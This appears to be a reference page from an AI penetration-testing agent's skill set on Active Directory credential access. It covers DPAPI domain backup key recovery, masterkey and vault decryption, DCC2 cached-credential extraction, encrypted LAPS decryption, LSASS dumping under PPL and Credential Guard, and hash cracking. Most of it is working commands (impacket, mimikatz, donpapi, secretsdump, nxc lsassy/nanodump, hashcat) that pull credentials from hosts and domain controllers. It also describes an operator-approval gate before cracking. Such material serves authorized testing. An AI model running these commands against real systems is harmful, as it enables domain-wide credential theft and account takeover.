# AD Credential Access — DPAPI, Cached Credentials, Encrypted LAPS & LSASS

## DPAPI, cached credentials & encrypted LAPS in AD scope

### DPAPI domain backup key

In a domain, every user masterkey is also backed up to the DCs under the **domain backup key**
(the `BCKUPKEY_*` secrets, MS-BKRP).
Recovering it (DA-equivalent / DCSync) unlocks every domain user's DPAPI-protected secrets offline —
browser passwords, Credential Manager/vault blobs, Wi-Fi keys, RDCMan `.rdg`:

```bash
dpapi.py backupkeys -t $DOMAIN/$USER:$PASS@$DC --export   # impacket: MS-BKRP/LSA retrieval of the domain backup key -> .pvk (DA-equivalent)
mimikatz# lsadump::backupkey /export                       # on a DC (live): writes ntds_capi_*.pfx/.pvk
# with the backup key, from the pod, against a host you hold admin on (logs in and collects its secrets):
donpapi collect -d "$DOMAIN" -u "$USER" -p "$PASS" -t $TARGET --pvkfile <domain_backupkey.pvk>
```

### User masterkeys, vault & Credential Manager

```bash
dpapi.py masterkey -file <masterkey-file> -sid <SID> -pvk <domain_backupkey.pvk>   # impacket, offline
pypykatz dpapi <blob> ...                                            # offline blob/masterkey parsing
# Windows-side: SharpDPAPI.exe triage /backupkey:<hex>; mimikatz dpapi::masterkey ... /backupkey:<hex>
```
Host-side layout: masterkeys `%APPDATA%\Microsoft\Protect\<SID>\`, vault blobs
`%LOCALAPPDATA%\Microsoft\Vault\<GUID>\`, Credential Manager targets via
`cmdkey /list` (the secrets themselves are the DPAPI blobs above). The live-host
variant — including the installed-app config/binary review that usually beats
cracking — is `skill_ref('windows-host-methodology', 'windows-discovery')`.

### Cached domain credentials (DCC2 / mscash2)

Domain logons cache a salted, iterated hash in a machine's SECURITY hive (`NL$*`
records; default 10 cached logons). They are local to each host and are NOT returned
by DCSync: take the SYSTEM+SECURITY(+SAM) hives from the host (`reg save`, or
`secretsdump.py -sam -security -system … LOCAL`), where they print as `$DCC2$…`.
Cracking is an operator-gated step: read the host's app configs and check for reuse
first, then request `gate_request(kind="crack", target=<dcc2.txt as in the command>,
tried=<what you checked first and what it showed>, next_step=<the exact command and
why>)` and follow its reply (`rules/core.md` §2). Only after approval, offline:

```bash
hashcat -m 2100 dcc2.txt /opt/lists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule   # MS Cache v2 (DCC2) — hashcat example hashes, mode 2100
/opt/tools/john/run/john --format=mscash2 dcc2.txt                       # $DCC2$<iterations>#<username>#<hash>; salt = lowercase username
```
DCC2 is PBKDF2-HMAC-SHA1 at 10240 iterations by default — a targeted/wordlist
attack, not a quick win. Mode 1100 is the older DCC1.

### Windows LAPS — encrypted passwords (modern semantics)

Modern Windows LAPS can store the password **encrypted** (`msLAPS-EncryptedPassword`) instead of
cleartext (`msLAPS-Password`) when `ADPasswordEncryptionEnabled` is on (needs a Server 2016+ DFL).
The blob is DPAPI-NG (CNG group protection) keyed off the domain's KDS root key, so:

- in-domain, decryption needs BOTH the read right on the attribute AND membership in
  `ADPasswordEncryptionPrincipal` (default Domain Admins) — read access alone yields ciphertext;
- offline, decryption needs the GKDI/KDS root key (recoverable with DCSync rights)
  via DPAPI-NG tooling (dpapi-ng) — not in the image: operator-provisioned;
- `nxc ldap <DC> -u … -M laps` and pyLAPS read whichever attribute set exists —
  check both (`references/credential-access.md` § LAPS (Local Administrator Password Solution) covers the read commands).

## LSASS on modern Windows (PPL / Credential Guard)

Detection: PPL via `HKLM\SYSTEM\CurrentControlSet\Control\Lsa!RunAsPPL`; Credential Guard (VBS)
via `HKLM\SYSTEM\CurrentControlSet\Control\Lsa!LsaCfgFlags` or
`Win32_DeviceGuard.SecurityServicesRunning` containing 1.

What that changes:

- Opening/dumping LSASS needs admin + `SeDebugPrivilege`; under PPL even that fails
  without a PPL-bypass tool (operator-provisioned — `command -v` first, else hand
  back the prerequisite).
- Under Credential Guard, NTLM hashes, TGTs and LSA secrets live in the isolated
  `LSAIso.exe`, not in LSASS — a *successful* dump can still be empty of domain
  secrets; don't conclude "no credentials" from it.
- Tools: `nxc smb <host> -u $USER -p $PASS -M lsassy` / `-M nanodump` /
  `-M handlekatz` (remote; pick per detection), procdump / comsvcs MiniDump on the
  host (fail under PPL), `pypykatz lsa minidump` offline. When LSASS is blocked,
  use the rights you actually hold instead: DCSync (replication rights), Kerberos
  ticket extraction, SAM/SYSTEM offline for local secrets.

### After PPL and Credential Guard

Each route needs administrator on the host, except the first; tests, gates and restores are in `skill_ref('windows-host-methodology', 'windows-cred-stores')` unless another page is named.

- **Remote Credential Guard** — with any account that has an SPN, get NTLM responses and service tickets for the current user's session: § Remote Credential Guard sessions answer a spoofed server.
- **Service tickets** — Credential Guard isolates TGT keys and NTLM hashes, not the service tickets in LSASS: export those.
- **WDigest** — Credential Guard on, `RunAsPPL` and HVCI off: § Credential Guard with WDigest re-enabled.
- **PPL without Credential Guard** — § PPL bypass for administrators.
- **PRT** — `TpmProtected : NO` in `dsregcmd /status`: § TPM-bound PRT and device keys.
- **Component downgrade** — `skill_ref('windows-host-methodology', 'windows-evasion-policy')` § Component downgrade (Windows Update / component store).

### Cracking extracted hashes

```bash
hashcat -m 1000 -w 4 -O -a 0 -o pot.txt ntds-hashes.txt /opt/lists/rockyou.txt -r /opt/rules/OneRuleToRuleThemStill.rule
```
Use HIBP NTLM corpus / weakpass.com wordlists for coverage; generate
targeted masks from cracked-so-far patterns with `statsgen.py`/`maskgen.py`
(pack — not in the image: operator-provisioned).
